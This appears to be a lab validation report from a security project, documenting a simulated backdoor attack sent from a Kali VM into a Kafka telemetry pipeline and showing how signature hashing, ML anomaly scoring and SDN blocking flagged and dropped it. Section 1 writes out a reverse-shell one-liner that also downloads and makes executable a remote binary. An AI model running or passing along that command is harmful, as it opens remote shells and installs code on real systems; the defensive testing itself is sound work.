# Kali Linux VM Attack Validation — Attack 7: Malware Backdoor Shell Payload (`MALWARE_BACKDOOR_SHELL` + Multi-Hash)

**Date:** `2026-12-11 17:02–17:03 IST (11:32–11:33 UTC)`  
**Attacker Environment:** Kali Linux VM (`10.0.2.15` via VirtualBox NAT → `192.168.0.32`)  
**Target:** `192.168.0.21:9092` (`city.telemetry.semantic`, `source_id = kali_backdoor_node`, `vGW-3`)  
**Session ID:** `obj1_obj2_live` (`OBJ12_kali_backdoor_node_00094`–`00096`, `id=20877, 20883, 20889`)

---

## 1. Kali Tool & Command Executed

* **Tool:** Python 3 `KafkaProducer` (`python3-kafka` on Kali Linux)
* **Mutated Reverse-Shell Payload (`108 bytes`):**
  `/bin/sh -i >& /dev/tcp/192.168.0.32/4444 0>&1; wget http://192.168.0.32/bot.bin -O /tmp/b && chmod +x /tmp/b`

---

## 2. Live Architecture Detection (`objective3_audit.db`)

| Architecture Layer | Evidence / Output Captured (`OBJ12_kali_backdoor_node_00094`–`00095`, `id=20877, 20883`) |
|---|---|
| **Layer 1 (Kafka + NIC)** | Received `kali_backdoor_node` with `payload_sample` (`108 bytes`), `val_ph = 7.1`, `val_tds = 420.0`. |
| **Layer 2 — Engine A (Physics)** | `state = "NORMAL"` (physical chemistry within normal bounds). |
| **Layer 2 — Engine B (Multi-Hash)** | `triggered_rules` included **`MULTIHASH_MALWARE_BACKDOOR_SHELL`**; `valid_hashes = 3`, `hash_confidence = 1.0`, **`ctph = 0.6161`**, **`nilsimsa = 0.8281`**, **`tlsh_q = 0.5938`**, **`fused_similarity = 0.6825`**, **`matched_signature = "MALWARE_BACKDOOR_SHELL"` (`is_match = true`)**. |
| **Layer 2 — Engine C (Hybrid ML)** | `iso_outlier = true`, `is_anomaly = true` (`0.9742–0.9796`). |
| **Layer 3–5 (Fusion, Trust & PEP)** | `fused_risk = 1.0`, `trust_score: 0.65 → 0.30 → 0.0`, `L2`, `PASSED_L2_APPROVAL_GATE`, `SDN_DROP_BLOCK`, `BLOCK`, `AWAITING_L2_APPROVAL`. |
| **Layer 6 (Grafana & AuditDB)** | Confirmed rows `id = 20877, 20883, 20889` (`kali_backdoor_node`) in `objective3_audit.db` and Grafana Layer 4/5 table. |

---

## 3. Tagged Visual Evidence

* **Figure K7.1 — Kali Linux Terminal Sending Mutated 108-Byte Backdoor Shell Payload (`1/3..3/3`):**  
  ![Figure K7.1: Kali Backdoor Terminal](kali_evidence_images/Kali_Attack7_Fig7_1_Backdoor_Terminal.png)

* **Figure K7.2 — Live Grafana Dashboard Showing `OBJ12_kali_backdoor_node` (`risk = 1`, `L2`, `BLOCK`):**  
  ![Figure K7.2: Grafana Backdoor Live](kali_evidence_images/Kali_Attack7_Fig7_2_Grafana_Backdoor.jpg)

* **Figure K7.3 — AuditDB Proof for `OBJ12_kali_backdoor_node_00096` (`id = 20889`):**  
  ![Figure K7.3: AuditDB Backdoor 96](kali_evidence_images/Kali_Attack7_Fig7_3_AuditDB_96.jpg)

* **Figure K7.4 — AuditDB Proof for `00094` (`id = 20877`) & `00095` (`id = 20883`, `MALWARE_BACKDOOR_SHELL`, `fused_similarity = 0.6825`):**  
  ![Figure K7.4: AuditDB Backdoor 94 and 95](kali_evidence_images/Kali_Attack7_Fig7_4_AuditDB_94_95.jpg)
